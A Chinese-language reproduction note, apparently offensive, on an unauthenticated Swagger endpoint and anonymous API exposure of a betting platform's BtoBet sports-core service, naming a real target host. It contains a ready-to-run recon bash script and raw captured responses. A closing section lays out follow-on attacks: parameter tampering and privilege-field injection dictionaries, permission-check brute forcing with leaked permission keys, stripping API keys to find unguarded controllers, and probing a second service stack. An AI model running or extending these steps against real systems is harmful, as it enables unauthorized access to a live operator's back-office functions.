# BtoBet Sb.WebApi（sports-core）Swagger 未鉴权 + 只读数据面暴露 — 复现笔记

## 结论
体育核心服务 `sports-core.<brand>.com` 是 **BtoBet.Sb.WebApi 7.5.0.71**（ASP.NET Core / Kestrel，前置 AWS CloudFront）。Swashbuckle 默认文档端点未做任何鉴权：
- `/swagger/v1/swagger.json` → 200，612784B，**180 path / 248 schema，无 securitySchemes**
- `/swagger/index.html` → 200，714B，`<title>Swagger UI</title>`（可交互调试全部 180 个接口）
- `/rest/FEW*` 系列只读接口匿名返回真实赛事、全量冠军盘赔率、汇率配置、语言资源（含后台权限键）
- 对照：`/rest/Report/BettingData` → **401 `Invalid X-API-Key!`**，`/rest/FEWPlayer/PlayerInfo` → `User not authenticated`

即：缺口精确落在**文档面**与**公开只读数据面**，敏感 B2B 写接口本身有 Key 门禁。

## 一键侦察脚本
```bash
#!/usr/bin/env bash
# 用法: ./btobet_recon.sh <host>   例: ./btobet_recon.sh sports-core.premierbet.com
set -u
H="https://${1:?host}"
D="./sb_out"; mkdir -p "$D"
C=(curl -sk --noproxy '*' -m 30 -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

echo "=== 1. swagger contract ==="
"${C[@]}" -D "$D/hdr.txt" -o "$D/swagger.json" \
  -w 'swagger.json : HTTP %{http_code} %{content_type} %{size_download}B\n' \
  "$H/swagger/v1/swagger.json"
grep -iE '^(server|via|x-cache|x-amz-cf-id|content-length|content-type):' "$D/hdr.txt"
"${C[@]}" -o "$D/swagger_ui.html" \
  -w 'swagger/index: HTTP %{http_code} %{content_type} %{size_download}B\n' "$H/swagger/index.html"

if [ -s "$D/swagger.json" ]; then
python3 - "$D/swagger.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
p=d.get("paths",{}); s=d.get("components",{}).get("schemas",{})
print("info    :", d.get("info"))
print("paths   :", len(p), " schemas:", len(s), " securitySchemes:", len(d.get("components",{}).get("securitySchemes",{}) or {}))
open("routes.txt","w").write("\n".join(
    f"{m.upper():6} {path}  [{op.get('operationId','-')}]"
    for path,v in p.items() for m,op in v.items() if m in ("get","post","put","delete","patch","head","options")))
PY
echo "--- high-value routes ---"
grep -Ei 'agent|user|permission|role|market|report|bettingdata|limit|wallet|shop' routes.txt | head -60
fi

echo "=== 2. anonymous read-only data plane ==="
"${C[@]}" -o "$D/outrights.json" -w 'SportOutrights: HTTP %{http_code} %{size_download}B\n' \
  "$H/rest/FEWFixture/SportOutrights?sportId=1&Culture=en"
"${C[@]}" -o "$D/upcoming.json"  -w 'Upcoming     : HTTP %{http_code} %{size_download}B\n' \
  "$H/rest/FEWHome/Upcoming?StartRecord=0&EndRecord=3&Culture=en"
"${C[@]}" -o "$D/lang.json"      -w 'LanguageRes  : HTTP %{http_code} %{size_download}B\n' \
  "$H/rest/FEWHome/LanguageResources?culture=en"
grep -oE '"Permission\.[A-Za-z]+"' "$D/lang.json" | sort -u | head -40

echo "=== 3. negative controls ==="
"${C[@]}" -o /dev/null -w 'random path : %{http_code} %{size_download}B (expect 404/0)\n' "$H/zzq-random-9f3a"
"${C[@]}" -o /dev/null -w 'BettingData : %{http_code} (expect 401 Invalid X-API-Key)\n' "$H/rest/Report/BettingData?shopId=1"
"${C[@]}" -o /dev/null -w 'PlayerInfo  : %{http_code} (expect not authenticated)\n' "$H/rest/FEWPlayer/PlayerInfo"
```

## 实测原始响应（2026-11-12 15:29–15:38 UTC，curl -sk，无任何认证头）

```http
GET /swagger/v1/swagger.json HTTP/2
Host: sports-core.<brand>.com
User-Agent: Mozilla/5.0 ... Chrome/130
```
```
HTTP/2 200
content-type: application/json;charset=utf-8
server: Kestrel
content-length: 612784

{"openapi":"3.0.1","info":{"title":"BtoBet.Sb.WebApi","version":"7.5.0.71"},"paths":{"/rest/Agent/CreateAgent":{...}}}
```

```http
GET /swagger/index.html HTTP/2
```
```
HTTP/2 200   714B   <title>Swagger UI</title>
```

```http
GET /rest/FEWFixture/SportOutrights?sportId=1&Culture=en HTTP/2
```
```
HTTP/2 200   608897B
[{"sid":1,"sn":"Football","tn":"UEFA Nations League",
  "n":"UEFA Nations League 26/27 ... - Winner",
  "o":[{"n":"Germany","o":"11.00"}]}]
```

```http
GET /rest/FEWHome/LanguageResources?culture=en HTTP/2
```
```
HTTP/2 200   371665B
{"c":"en","res":{" Permission.ManageMarkets":"Manage Markets",
 " Permission.CashoutMargin":"Cashout Margin",
 " Permission.ManageBoostedOdds":"Manage Boosted Odds",
 " Permission.BIReportingSyncBetSlips":"BI Reporting Sync BetSlips", ...}}
```

阴性对照：
```
GET /zzq-random-9f3a                     -> 404  content-length: 0
GET /rest/Report/BettingData?shopId=1    -> 401  Invalid X-API-Key!
GET /rest/FEWPlayer/PlayerInfo           -> User not authenticated
```

## 拿到契约后怎么用
1. `jq -r '.paths|keys[]' swagger.json` 先按控制器分组；BtoBet 的 `operationId` 一般直接等于方法名，`CreateAgent` / `CreateUser` / `SetPermissions` / `BettingData` 这类后台能力一眼可见。
2. 用 `components.schemas` 反推请求体字段与必填约束 → 给参数篡改/越权字段注入（`AgentId`、`ShopId`、`RoleId`、`Limit*`）准备字典。
3. 用 LanguageResources 里的 `Permission.*` 键名当权限枚举字典，去撞 `/rest/User/*`、`/rest/Role/*` 之类接口的权限校验缺口。
4. 对 `/rest/*` 逐个去掉 `X-API-Key` 试：本例 `Report/BettingData` 有门禁，但并非所有控制器都挂了过滤器，按控制器成组枚举效率最高。
5. `SportOutrights` / `Upcoming` 返回的 `mid`（matchId）/`tid`（tournamentId）/`sid` 是后续探测其它 `FEW*` 只读接口的自然主键。

## 参考：同品牌另一条独立链路
`users-api` / `sports-api` / `gaming-api` / `bet-builder-api` 四个子域是 **Spring Boot + springdoc**，暴露在 `/na/v3/api-docs`（`/na/` 区域前缀，常规字典容易漏），与本文这条 .NET/Kestrel 的 `sports-core` 是两套完全不同的服务与栈，侦察时两条都要打。